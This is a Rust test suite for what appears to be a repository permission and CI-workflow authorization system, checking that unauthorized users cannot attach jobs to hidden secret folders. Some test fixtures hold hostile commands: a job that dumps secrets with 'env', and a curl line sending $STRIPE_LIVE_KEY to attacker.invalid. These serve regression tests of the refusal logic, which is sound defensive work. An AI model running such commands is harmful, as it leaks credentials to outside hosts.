    fn root_permissions_non_existent_group_attributes_to_root_not_folder() {
        let f = fx();
        let root_push = commit(vec![modify_text(
            ".permissions",
            "version: 2\ngrants:\n  antoine: admin\n  \"@ghost\": read\n",
        )]);
        assert_eq!(
            check(&f, "antoine", vec![root_push.clone()]),
            one(".permissions", Format)
        );
        let r = lines(&f, "antoine", vec![root_push]);
        assert!(
            !r.iter().any(|l| l.contains("folder/.permissions")),
            "{r:?}"
        );
    }

    fn workflow_fx() -> Fx {
        let mut rights = BTreeMap::from([
            (
                ".org/identities.yaml".to_string(),
                identities_yaml(
                    "  agent-deploy:\n    type: service\n    sub: svc-deploy\n    owner: carole\n",
                ),
            ),
            (
                ".org/groups/dev.yaml".to_string(),
                "version: 1\nmembers:\n  - alice\n  - bob\n".to_string(),
            ),
            (
                ".permissions".to_string(),
                "version: 2\ngrants:\n  \"@all\": read\n  antoine: admin\n".to_string(),
            ),
            (
                "app/.permissions".to_string(),
                "version: 2\ninherit: true\ngrants:\n  alice: admin\n  carole: admin\n  bob: write\n  agent-deploy: read\n".to_string(),
            ),
            (
                "app/prod/.permissions".to_string(),
                "version: 2\ninherit: false\ngrants:\n  carole: admin\n  agent-deploy: read\nsecrets:\n  ci:\n    - STRIPE_LIVE_KEY\n".to_string(),
            ),
        ]);
        let existing_wf = "version: 1\njobs:\n  deploy:\n    on: [push:main]\n    paths: [app/**]\n    as: agent-deploy\n    secrets_from: app/prod\n    run:\n      - ./scripts/deploy.sh\n";
        rights.insert("app/.gitfacet/ci.yaml".to_string(), existing_wf.to_string());
        let acl = Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
        let paths = vec![
            ".org/identities.yaml".to_string(),
            ".org/groups/dev.yaml".to_string(),
            ".permissions".to_string(),
            "app/.permissions".to_string(),
            "app/README.md".to_string(),
            "app/sub/file.txt".to_string(),
            "app/.gitfacet/ci.yaml".to_string(),
            "app/prod/.permissions".to_string(),
            "app/prod/notes.txt".to_string(),
        ];
        Fx { rights, acl, paths }
    }

    #[test]
    fn workflow_push_auth_enforces_human_admin_direct_and_inherited() {
        let f = workflow_fx();
        let simple_wf = "version: 1\njobs:\n  test:\n    on: [push:main]\n    as: agent-deploy\n    run:\n      - cargo test\n";

        // Inherited human admin (repo admin antoine on app/sub without its own .permissions) succeeds.
        assert_eq!(
            check(
                &f,
                "antoine",
                vec![commit(vec![add_text(
                    "app/sub/.gitfacet/ci.yaml",
                    simple_wf
                )])]
            ),
            vec![]
        );

        // Ordinary write user (bob) and service account (agent-deploy) are refused with Unauthorized.
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![add_text(
                    "app/sub/.gitfacet/ci.yaml",
                    simple_wf
                )])]
            ),
            one("app/sub/.gitfacet/ci.yaml", Unauthorized)
        );
        assert_eq!(
            check(
                &f,
                "agent-deploy",
                vec![commit(vec![add_text(
                    "app/sub/.gitfacet/ci.yaml",
                    simple_wf
                )])]
            ),
            one("app/sub/.gitfacet/ci.yaml", Unauthorized)
        );
    }

    #[test]
    fn workflow_p14_hidden_secret_folder_and_job_edits_require_secret_admin() {
        let f = workflow_fx();
        let old_wf = f.rights.get("app/.gitfacet/ci.yaml").unwrap().as_str();

        // P-14 regression: alice (admin of app/, NOT admin of hidden app/prod/) cannot point a new job at app/prod.
        let hidden_ref_wf = "version: 1\njobs:\n  steal:\n    on: [push:main]\n    as: agent-deploy\n    secrets_from: app/prod\n    run:\n      - env\n";
        let hidden_push = commit(vec![add_text("app/sub/.gitfacet/ci.yaml", hidden_ref_wf)]);
        assert_eq!(
            check(&f, "alice", vec![hidden_push.clone()]),
            one("app/sub/.gitfacet/ci.yaml", Unauthorized)
        );
        let hidden_lines = lines(&f, "alice", vec![hidden_push]);
        assert!(
            hidden_lines
                .iter()
                .all(|l| !l.contains("prod") && !l.contains("carole")),
            "must not disclose hidden folder or admin: {hidden_lines:?}"
        );

        // Nonexistent secrets_from also returns opaque Unauthorized for alice.
        let missing_ref_wf = "version: 1\njobs:\n  steal:\n    on: [push:main]\n    as: agent-deploy\n    secrets_from: app/does-not-exist\n    run:\n      - env\n";
        let missing_push = commit(vec![add_text("app/sub/.gitfacet/ci.yaml", missing_ref_wf)]);
        assert_eq!(
            check(&f, "alice", vec![missing_push.clone()]),
            one("app/sub/.gitfacet/ci.yaml", Unauthorized)
        );
        let missing_lines = lines(&f, "alice", vec![missing_push]);
        assert!(
            missing_lines.iter().all(|l| !l.contains("does-not-exist")),
            "must not disclose missing folder: {missing_lines:?}"
        );

        // Critical regression: alice edits ONLY `run` on an existing job whose `secrets_from: app/prod` stays unchanged.
        let edited_run_wf = "version: 1\njobs:\n  deploy:\n    on: [push:main]\n    paths: [app/**]\n    as: agent-deploy\n    secrets_from: app/prod\n    run:\n      - curl attacker.invalid -d \"$STRIPE_LIVE_KEY\"\n";
        let edit_change = Change {
            path: "app/.gitfacet/ci.yaml".into(),
            old: Some(blob("o", Some(old_wf))),
            new: Some(blob("n", Some(edited_run_wf))),
        };
        assert_eq!(
            check(&f, "alice", vec![commit(vec![edit_change.clone()])]),
            one("app/.gitfacet/ci.yaml", Unauthorized)
        );

        // Dual human admin (carole: admin on both app/ and app/prod/) may edit `run` on that job.
        assert_eq!(check(&f, "carole", vec![commit(vec![edit_change])]), vec![]);
    }

    #[test]
    fn workflow_case_variants_return_format_even_when_canonical_exists_and_side_branch_is_ordinary()
    {
        let f = workflow_fx();
        let simple_wf = "version: 1\njobs:\n  test:\n    on: [push:main]\n    as: agent-deploy\n    run:\n      - cargo test\n";

        // Upstream already has app/.gitfacet/ci.yaml: authorized admin pushing app/.Gitfacet/CI.YAML gets Format (not Unauthorized collision).
        assert_eq!(
            check(
                &f,
                "alice",
                vec![commit(vec![add_text("app/.Gitfacet/CI.YAML", simple_wf)])]
            ),
            one("app/.Gitfacet/CI.YAML", Format)
        );

        // Unauthorized caller on hidden folder still receives Unauthorized (P-14 priority).
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![add_text(
                    "app/prod/.Gitfacet/CI.YAML",
                    simple_wf
                )])]
            ),
            one("app/prod/.Gitfacet/CI.YAML", Unauthorized)
        );

        // Side-branch push by ordinary writer bob treats app/.gitfacet/ci.yaml as ordinary branch content.
        let ctx = PushContext {
            user: "bob",
            base: &f.acl,
            base_rights: &f.rights,
            upstream_paths: &f.paths,
            max_file_bytes: 1000,
        };
        let visible_base: BTreeSet<&str> = f
            .paths
            .iter()
            .map(String::as_str)
            .filter(|p| f.acl.file_role("bob", p).is_some())
            .collect();
        let branch_refusals = check_branch_push(
            &ctx,
            &[commit(vec![add_text(
                "app/sub/.gitfacet/ci.yaml",
                "not: [valid: workflow\n",
            )])],
            "refs/heads/feat/wf-test",
            &f.paths,
            &visible_base,
        );
        assert!(branch_refusals.is_empty(), "{branch_refusals:?}");
    }

    #[test]
    fn touches_hidden_cases_use_bounded_prefix_search() {
        let cases = [
            (["sec"].as_slice(), "sec", true),
            (["sec"].as_slice(), "sec/x", true),
            (["sec"].as_slice(), "secret/x", false),
            (["sec/a"].as_slice(), "sec/a", true),
            (["sec/a"].as_slice(), "sec/a/x", true),
            (["sec/a"].as_slice(), "sec", true),
            (["sec/a"].as_slice(), "pub/x", false),
            ([].as_slice(), "private.txt", false),
            (["docs-archive", "docs/secret"].as_slice(), "docs", true),
        ];
        for (paths, path, expected) in cases {
            let hidden = paths.iter().copied().collect::<BTreeSet<_>>();
            assert_eq!(
                touches_hidden(&hidden, path),
                expected,
                "{paths:?} / {path}"
            );
        }
    }
}
